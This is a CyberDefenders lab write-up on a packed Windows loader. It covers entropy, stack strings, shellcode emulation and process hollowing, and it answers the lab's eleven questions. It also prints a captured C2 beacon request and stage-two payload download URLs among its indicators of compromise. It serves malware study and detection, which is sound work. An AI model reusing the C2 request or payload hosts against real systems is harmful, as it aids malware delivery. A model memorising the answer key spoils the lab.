# Malware Analysis Write-Up: Packed Shellcode Loader & Process Hollowing

## Overview

This write-up ( `Ransomed Lab` on cyberdefenders) documents the static, dynamic, and network analysis of a packed 32-bit Windows executable (`challenge.exe`). Throughout the investigation, we unpack multiple stages, analyze stack-based string obfuscation, emulate the extracted shellcode, identify a **Process Hollowing** injection chain, and capture the malware's C2 beaconing and second-stage payload downloads in an isolated lab environment

### Tools Used
- **Static Analysis:** Detect It Easy (DiE), IDA Pro
- **Dynamic Analysis & Debugging:** x32dbg
- **Shellcode Emulation:** scdbg
- **Network & Behavioral Simulation:** Wireshark, INetSim (REMnux)

---

## Summary of Answers

| # | Question | Answer |
| :-: | :--- | :--- |
| **Q1** | What is the value of entropy? | `7.677` |
| **Q2** | What is the number of sections? | `4` |
| **Q3** | What is the name of the technique used to obfuscate string? | `Stack Strings` |
| **Q4** | What is the API that used malware-allocated memory to write shellcode? | `VirtualAlloc` |
| **Q5** | What is the protection of allocated memory? | `ERW` |
| **Q6** | What assembly instruction is used to transfer execution to the shellcode? | `jmp dword ptr ss:[ebp-4]` |
| **Q7** | What is the number of functions the malware resolves from `kernel32`? | `16` |
| **Q8** | The malware obfuscates two strings after calling `RegisterClassExA`. What is the first string? | `saodkfnosa9uin` |
| **Q9** | What is the value of `dwCreationFlags` of `CreateProcessA`? | `0x08000004` |
| **Q10** | The Malware uses a process injection technique. What is its name? | `Process Hollowing` |
| **Q11** | What is the API used to write the payload into the target process? | `WriteProcessMemory` |

---

## Phase 1: Static Triage & Initial Unpacking Stub

### Q1: What is the value of entropy?
**Answer:** `7.677`

### Q2: What is the number of sections?
**Answer:** `4`

Opening `challenge.exe` in **Detect It Easy (DiE)** reveals a 32-bit PE file (`PE32`) with an overall entropy of **7.67720** (`packed (95%)`), strongly indicating that the binary is packed or encrypted

Inspection of the PE structure shows **4 sections**:
1. `.text` — Entropy: `7.84409` *(packed)*
2. `.data` — Entropy: `0.43602` *(not packed)*
3. `.rsrc` — Entropy: `6.38640` *(not packed)*
4. `.reloc` — Entropy: `7.73651` *(packed)*

![Detect It Easy Entropy and Sections](ransomed/01_die_entropy_sections.png)

### Static Analysis of the Entry Point (`start`) in IDA Pro

Decompiling the `start` function in IDA Pro shows the packer's initial stub:
1. It walks the PEB (`NtCurrentTeb()->ProcessEnvironmentBlock->Ldr->InLoadOrderModuleList.Flink`) to dynamically locate `kernel32.dll` (matching `'2E3K'`)
2. It parses the export table and searches for an API whose name ends with `0x00746365` (`"ect\0"`, derived from `15255242 / 2 = 7627621`), which resolves to **`VirtualProtect`**
3. It calls `VirtualProtect` on `ImageBaseAddress + 0x1BB000` (size `0x30000`) with protection `0x40` (`'@'`, i.e., `PAGE_EXECUTE_READWRITE`)
4. It decrypts and relocates the next stage (`sub_49D534` and the XOR loop with key `0x96DB44BE`) before transferring execution via `JUMPOUT(0x49D558)`

![IDA Pro PEB Walking and API Resolution](ransomed/02_ida_peb_walking.png)

![IDA Pro Decryption Loop and JUMPOUT](ransomed/03_ida_decryption_jumpout.png)

![IDA Pro VirtualProtect Name Check Comment](ransomed/04_ida_virtualprotect_hash.png)

Setting a breakpoint on `kernel32.VirtualProtect` in **x32dbg** confirms these exact parameters (`lpAddress = 005BB000`, `dwSize = 00030000`, `flNewProtect = 00000040`) and allows us to step out of `kernelbase.VirtualProtect` into the unpacked code

![x32dbg Breakpoint on VirtualProtect](ransomed/05_x32dbg_virtualprotect_bp.png)

![x32dbg Returning from VirtualProtect](ransomed/06_x32dbg_virtualprotect_ret.png)

---

## Phase 2: String Obfuscation & Shellcode Extraction

### Q3: What is the name of the technique used to obfuscate string?
**Answer:** `Stack Strings`

To evade static string analysis (`strings` / YARA signatures), the malware constructs sensitive DLL and API names dynamically byte-by-byte or chunk-by-chunk at runtime rather than storing them as contiguous ASCII strings in `.rdata`

In `sub_49BEE0`, we observe `kernel32.dll` (`'nrek'`, `'le'`, `'3'`, `'2.dl'`, `'l'`) and `VirtualProtect` (`'triV'`, `'u'`, `'alPr'`, `'ot'`, `'ect'`) assembled piece by piece before calling `GetModuleHandleA` and `GetProcAddress`:

![IDA Pro Dynamic String Construction](ransomed/07_ida_stack_strings.png)

Similarly, inside the unpacked shellcode (at `02CC0630`), classic **Stack Strings** are pushed onto the stack one byte at a time (`mov byte ptr ss:[ebp-128], 75` `'u'`, `'s'`, `'e'`, `'r'`, `'3'`, `'2'`, `0`, followed by `MessageBoxA`):

![x32dbg Stack Strings in Shellcode](ransomed/08_x32dbg_shellcode_stack_strings.png)

---

### Q4: What is the API that used malware-allocated memory to write shellcode?
**Answer:** `VirtualAlloc`

To catch the malware allocating memory for its shellcode payload, we set a breakpoint on `kernel32.VirtualAlloc` in **x32dbg**. Execution breaks directly on `VirtualAlloc`, which reserves and commits a new memory buffer for the next stage

![x32dbg Breakpoint on VirtualAlloc](ransomed/09_x32dbg_virtualalloc_bp.png)


---

### Q5: What is the protection of allocated memory?
**Answer:** `ERW`  
As we see in the picture below, we obviously see the value `00000040` on the stack, which indicates `ERW permission` within designated memory and the value `eax = 1` meaning the function runs successfully
![x32dbg Memory Map Showing ERW Protection](ransomed/06_x32dbg_virtualprotect_ret.png)

After returning from `VirtualAlloc`, the newly allocated base address is returned in `EAX` (`02CC0000`). Checking the **Memory Map** tab in x32dbg for `02CC0000` (size `0011B000`, Type `PRV`) shows its memory protection is **`ERW`** (`ERW--` — Execute, Read, Write / `PAGE_EXECUTE_READWRITE`)

![x32dbg Memory Map Showing ERW Protection](ransomed/10_x32dbg_memory_map_erw.png)

---

### Q6: What assembly instruction is used to transfer execution to the shellcode?
**Answer:** `jmp dword ptr ss:[ebp-4]`

Stepping through the unpacking routine after `VirtualAlloc` returns (`EAX = 02CC0000`), the malware writes and decrypts the shellcode into the allocated buffer and stores the entry pointer at `[ebp-4]`. At address `02B8450D`, execution is transferred directly to the shellcode using:

```nasm
jmp dword ptr ss:[ebp-4]
```

![x32dbg Jump to Shellcode Instruction](ransomed/11_x32dbg_jmp_shellcode.png)

---

## Phase 3: Shellcode Analysis & API Resolution

### Q7: What is the number of functions the malware resolves from `kernel32`?
**Answer:** `16`

We dump the `0x11B000`-byte `ERW` memory region (`02CC0000`) to disk as `challenge.bin` and emulate it using **`scdbg`**:

```powershell
.\scdbg /f C:\Tools\scdbg\challenge.bin
```

The emulation log shows the shellcode loading `user32`, `kernel32`, and `ntdll.dll`. Under `LoadLibraryA(kernel32)`, it dynamically resolves **16 functions** via `GetProcAddress`:

1. `WinExec`
2. `CreateFileA`
3. `WriteFile`
4. `CloseHandle`
5. `CreateProcessA`
6. `GetThreadContext`
7. `VirtualAlloc`
8. `VirtualAllocEx`
9. `VirtualFree`
10. `ReadProcessMemory`
11. `WriteProcessMemory`
12. `SetThreadContext`
13. `ResumeThread`
14. `WaitForSingleObject`
15. `GetModuleFileNameA`
16. `GetCommandLineA`

![scdbg Shellcode Emulation Output](ransomed/12_scdbg_api_resolution.png)

---

### Q8: The malware obfuscates two strings after calling `RegisterClassExA`. What is the first string?
**Answer:** `saodkfnosa9uin`

Because `scdbg` halts on an unhooked call to `user32.RegisterClassExA`, we resume live debugging in **x32dbg** and step past `RegisterClassExA`. At `02CB052D`, two deobfuscated strings are loaded into registers and pushed onto the stack as arguments:
- **First string (`EDX` / `[esp+4]`):** `saodkfnosa9uin`
- **Second string (`ECX` / `[esp+8]`):** `mfoaskdfnoa`

![x32dbg Deobfuscated Strings After RegisterClassExA](ransomed/13_x32dbg_deobfuscated_strings.png)

---

## Phase 4: Process Injection Analysis

### Q9: What is the value of `dwCreationFlags` of `CreateProcessA`?
**Answer:** `0x08000004`

Setting a breakpoint on `kernel32.CreateProcessA` reveals the malware spawning a child instance of itself (`C:\MalwareLab\temp_extract_dir\challenge.exe`)

![x32dbg Breakpoint on CreateProcessA](ransomed/14_x32dbg_createprocessa_bp.png)

Checking the Microsoft Win32 API specification for `CreateProcessA`, `dwCreationFlags` is the **6th parameter**:

![CreateProcessA Syntax Documentation](ransomed/15_msdn_createprocessa_syntax.png)

Reading the 6th argument on the stack (`007EB758`) gives **`0x08000004`**, which is a combination of two process creation flags:
- `0x08000000` (`CREATE_NO_WINDOW`) — hides the console window
- `0x00000004` (`CREATE_SUSPENDED`) — starts the primary thread in a suspended state so its memory can be hollowed out

---

### Q10: The Malware uses a process injection technique. What is its name?
**Answer:** `Process Hollowing`

Reviewing the APIs resolved by the shellcode in Q7 alongside the `CREATE_SUSPENDED` flag observed in Q9 reveals the textbook **Process Hollowing** (MITRE ATT&CK **T1055.012**) execution chain:

1. `CreateProcessA` (with `CREATE_SUSPENDED` = `0x4`)
2. `NtUnmapViewOfSection` (hollows out the legitimate image from the suspended process)
3. `VirtualAllocEx` (allocates memory in the remote target process)
4. `WriteProcessMemory` / `NtWriteVirtualMemory` (writes the malicious PE payload into the target process)
5. `GetThreadContext` & `SetThreadContext` (updates the entry point / thread context to point to the injected payload)
6. `ResumeThread` (resumes execution of the hollowed process)

![MITRE ATT&CK Process Hollowing Overview](ransomed/16_mitre_process_hollowing.png)

- you can go over here to see further details: https://attack.mitre.org/techniques/T1055/012/

---

### Q11: What is the API used to write the payload into the target process?
**Answer:** `WriteProcessMemory`

Setting a breakpoint on `kernel32.WriteProcessMemory` in **x32dbg** confirms that the malware uses `WriteProcessMemory` to copy its payload into the suspended target process (process handle `0x000001A8`, base address `0x0020B008`)

![x32dbg Breakpoint on WriteProcessMemory](ransomed/17_x32dbg_writeprocessmemory_bp.png)

---

## Phase 5: Dynamic & Network Behavior (Post-Unpacking IOCs)

Allowing the malware to execute end-to-end in an isolated lab (`Window 11` routed to a **REMnux** gateway running **INetSim** and **Wireshark**) reveals its post-injection behavior as a **downloader / loader**:

1. **C2 Check-in Beacon:** The injected payload sends periodic HTTP GET requests (every ~5 seconds) to `tzgl[.]org` with a unique host/campaign identifier (`pid`) and `User-Agent: Microsoft Internet Explorer`:
   ```http
   GET /fhsgtsspen6/get.php?pid=C92D9470E5AE91345F0F49FD2E79EC23&first=true HTTP/1.1
   User-Agent: Microsoft Internet Explorer
   Host: tzgl.org
   ```

![Wireshark C2 HTTP Beacon](ransomed/18_wireshark_c2_beacon.png)

![Wireshark HTTP Traffic Overview](ransomed/19_wireshark_http_overview.png)

2. **Second-Stage Payload Downloads & Execution:** INetSim logs show the malware fetching two additional executables (`build2.exe` and `build3.exe`), saving them under `%LOCALAPPDATA%\72962bb5-3441-4ab3-9978-5347a21e658f\`, and executing them (which triggers INetSim's default simulated GUI binary):

![INetSim HTTP Logs Showing C2 and Payload Downloads](ransomed/20_inetsim_http_logs.png)

![Dropped Payloads Executing in Lab VM](ransomed/21_vm_dropped_payloads.png)

### Indicators of Compromise (IOCs)

| Type | Indicator | Notes |
| :--- | :--- | :--- |
| **C2 URL** | `hxxp://tzgl[.]org/fhsgtsspen6/get.php?pid=C92D9470E5AE91345F0F49FD2E79EC23&first=true` | Initial & periodic C2 beacon |
| **Payload URL** | `hxxp://kotob[.]top/dl/build2.exe` | Stage-2 executable download |
| **Payload URL** | `hxxp://tzgl[.]org/files/1/build3.exe` | Stage-2 executable download |
| **User-Agent** | `Microsoft Internet Explorer` | Hardcoded HTTP User-Agent |
| **File Path** | `C:\Users\<User>\AppData\Local\72962bb5-3441-4ab3-9978-5347a21e658f\build2.exe` | Dropped stage-2 binary |
| **File Path** | `C:\Users\<User>\AppData\Local\72962bb5-3441-4ab3-9978-5347a21e658f\build3.exe` | Dropped stage-2 binary |
| **MITRE ATT&CK** | `T1027.002` (Software Packing), `T1027` (Stack Strings), `T1055.012` (Process Hollowing), `T1071.001` (Web Protocols) | Observed TTPs |
